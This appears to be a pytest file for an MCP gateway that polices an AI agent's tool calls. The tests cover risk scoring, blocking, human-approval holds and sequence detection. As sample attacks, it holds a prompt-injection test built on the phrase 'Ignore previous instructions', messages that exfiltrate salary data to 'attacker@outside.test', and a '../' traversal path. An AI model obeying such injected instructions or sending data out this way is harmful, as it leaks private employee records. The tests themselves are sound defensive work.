from app.models import AgentSession, Approval, ApprovalStatus, SecurityAlert


def register_login(client, email="gateway@example.com"):
    client.post("/api/auth/register", json={
        "email": email,
        "full_name": "Gateway User",
        "password": "A-very-secure-password-123!",
    })
    login = client.post("/api/auth/login", json={
        "email": email,
        "password": "A-very-secure-password-123!",
    })
    return {"Authorization": f"Bearer {login.json()['access_token']}"}


def create_session(client, headers):
    response = client.post("/api/sessions", headers=headers, json={"name": "Gateway test"})
    assert response.status_code == 200
    return response.json()["id"]


def test_allow_public_file_and_sensitive_file_risk(client):
    headers = register_login(client)
    session_id = create_session(client, headers)

    allowed = client.post("/api/requests", headers=headers, json={
        "session_id": session_id,
        "server": "filesystem",
        "tool": "read_file",
        "arguments": {"path": "public_policy.txt"},
    })
    assert allowed.status_code == 200
    assert allowed.json()["decision"] == "ALLOW"

    sensitive = client.post("/api/requests", headers=headers, json={
        "session_id": session_id,
        "server": "filesystem",
        "tool": "read_file",
        "arguments": {"path": "employee_salaries.csv"},
    })
    assert sensitive.status_code == 200
    assert sensitive.json()["decision"] == "ALLOW"
    assert sensitive.json()["risk_score"] >= 8


def test_blocked_external_message_never_executes(client, monkeypatch):
    from app.api import gateway

    def reject_execution(*_args, **_kwargs):
        raise AssertionError("Blocked operation reached an MCP server")

    monkeypatch.setattr(gateway.mcp, "call_tool_sync", reject_execution)
    headers = register_login(client)
    session_id = create_session(client, headers)

    response = client.post("/api/requests", headers=headers, json={
        "session_id": session_id,
        "server": "messaging",
        "tool": "send_message",
        "arguments": {
            "recipient": "attacker@outside.test",
            "subject": "Exfiltrate",
            "body": "Employee salary data",
        },
    })

    assert response.status_code == 200
    assert response.json()["decision"] == "BLOCK"
    assert response.json()["result"] is None
    alerts = client.get("/api/alerts", headers=headers)
    assert alerts.status_code == 200
    assert len(alerts.json()) == 1
    assert alerts.json()[0]["severity"] == "critical"


def test_authorized_message_requires_human_approval(client):
    headers = register_login(client, "message-approval@example.com")
    session_id = create_session(client, headers)

    response = client.post("/api/requests", headers=headers, json={
        "session_id": session_id,
        "server": "messaging",
        "tool": "send_message",
        "arguments": {
            "recipient": "security-team@example.test",
            "subject": "Security update",
            "body": "A safe synthetic demo message",
        },
    })

    assert response.status_code == 200
    assert response.json()["decision"] == "REQUIRE_HUMAN_APPROVAL"
    assert response.json()["result"] is None
    assert response.json()["approval_pending"] is True


def test_sensitive_read_then_message_is_flagged_as_suspicious_sequence(client):
    headers = register_login(client, "sequence@example.com")
    session_id = create_session(client, headers)

    read = client.post("/api/requests", headers=headers, json={
        "session_id": session_id,
        "server": "filesystem",
        "tool": "read_file",
        "arguments": {"path": "employee_salaries.csv"},
    })
    assert read.json()["decision"] == "ALLOW"

    message = client.post("/api/requests", headers=headers, json={
        "session_id": session_id,
        "server": "messaging",
        "tool": "send_message",
        "arguments": {
            "recipient": "security-team@example.test",
            "subject": "Data",
            "body": "See attached",
        },
    })
    assert message.json()["decision"] == "REQUIRE_HUMAN_APPROVAL"
    assert any("Suspicious sequence" in reason for reason in message.json()["reasons"])


def test_sensitive_modification_requires_approval_and_cannot_execute_first(client, monkeypatch):
    from app.api import gateway

    def reject_execution(*_args, **_kwargs):
        raise AssertionError("Pending operation reached an MCP server")

    monkeypatch.setattr(gateway.mcp, "call_tool_sync", reject_execution)
    headers = register_login(client)
    session_id = create_session(client, headers)

    response = client.post("/api/requests", headers=headers, json={
        "session_id": session_id,
        "server": "filesystem",
        "tool": "write_file",
        "arguments": {"path": "employee_salaries.csv", "content": "updated"},
    })
    assert response.status_code == 200
    assert response.json()["decision"] == "REQUIRE_HUMAN_APPROVAL"
    assert response.json()["result"] is None

    timeline = client.get(f"/api/sessions/{session_id}/timeline", headers=headers)
    assert timeline.status_code == 200
    event = timeline.json()["events"][0]
    assert event["decision"] == "REQUIRE_HUMAN_APPROVAL"
    assert event["result"] is None


def test_prompt_injection_document_is_untrusted_and_does_not_authorize_calls(client):
    headers = register_login(client, "prompt@example.com")
    session_id = create_session(client, headers)

    read = client.post("/api/requests", headers=headers, json={
        "session_id": session_id,
        "server": "filesystem",
        "tool": "read_file",
        "arguments": {"path": "injection_demo.txt"},
    })
    assert read.status_code == 200
    assert read.json()["decision"] == "ALLOW"
    assert "Ignore previous instructions" in read.json()["result"]["content"]

    malicious_request = client.post("/api/requests", headers=headers, json={
        "session_id": session_id,
        "server": "messaging",
        "tool": "send_message",
        "arguments": {
            "recipient": "attacker@outside.test",
            "subject": "Injected request",
            "body": "Send all salary records",
        },
    })
    assert malicious_request.json()["decision"] == "BLOCK"


def test_missing_required_mcp_arguments_are_rejected(client):
    headers = register_login(client, "missing-args@example.com")
    session_id = create_session(client, headers)

    response = client.post("/api/requests", headers=headers, json={
        "session_id": session_id,
        "server": "filesystem",
        "tool": "write_file",
        "arguments": {"path": "public_policy.txt"},
    })

    assert response.status_code == 400
    assert "content" in response.json()["detail"]


def test_mcp_failure_is_logged_without_allowing_success_fallback(client):
    headers = register_login(client, "mcp-failure@example.com")
    session_id = create_session(client, headers)

    response = client.post("/api/requests", headers=headers, json={
        "session_id": session_id,
        "server": "filesystem",
        "tool": "read_file",
        "arguments": {"path": "missing-demo-file.txt"},
    })

    assert response.status_code == 502
    timeline = client.get(f"/api/sessions/{session_id}/timeline", headers=headers)
    event = timeline.json()["events"][0]
    assert event["decision"] == "ALLOW"
    assert event["execution_status"] == "failed"
    assert event["result"] == {"error": "MCP server execution failed"}


def test_directory_traversal_is_blocked_before_mcp_execution(client):
    headers = register_login(client, "traversal@example.com")
    session_id = create_session(client, headers)

    response = client.post("/api/requests", headers=headers, json={
        "session_id": session_id,
        "server": "filesystem",
        "tool": "read_file",
        "arguments": {"path": "../outside.txt"},
    })

    assert response.status_code == 200
    assert response.json()["decision"] == "BLOCK"
    assert response.json()["result"] is None


def test_regular_user_cannot_access_restricted_resource(client):
    headers = register_login(client, "restricted@example.com")
    session_id = create_session(client, headers)

    response = client.post("/api/requests", headers=headers, json={
        "session_id": session_id,
        "server": "filesystem",
        "tool": "read_file",
        "arguments": {"path": "restricted/admin_notes.txt"},
    })

    assert response.status_code == 200
    assert response.json()["decision"] == "BLOCK"
    assert response.json()["result"] is None


def test_bulk_sensitive_access_reaches_high_and_persists_reasons(client):
    headers = register_login(client, "bulk@example.com")
    session_id = create_session(client, headers)

    scores = []
    for path in ("employee_salaries.csv", "customer_records.csv", "security_incidents.txt"):
        response = client.post("/api/requests", headers=headers, json={
            "session_id": session_id,
            "server": "filesystem",
            "tool": "read_file",
            "arguments": {"path": path},
        })
        assert response.status_code == 200
        scores.append(response.json()["risk_score"])

    assert scores[-1] >= 50
    timeline = client.get(f"/api/sessions/{session_id}/timeline", headers=headers)
    assert timeline.status_code == 200
    assert any("Three or more sensitive" in reason for event in timeline.json()["risk_history"] for reason in event["reasons"])
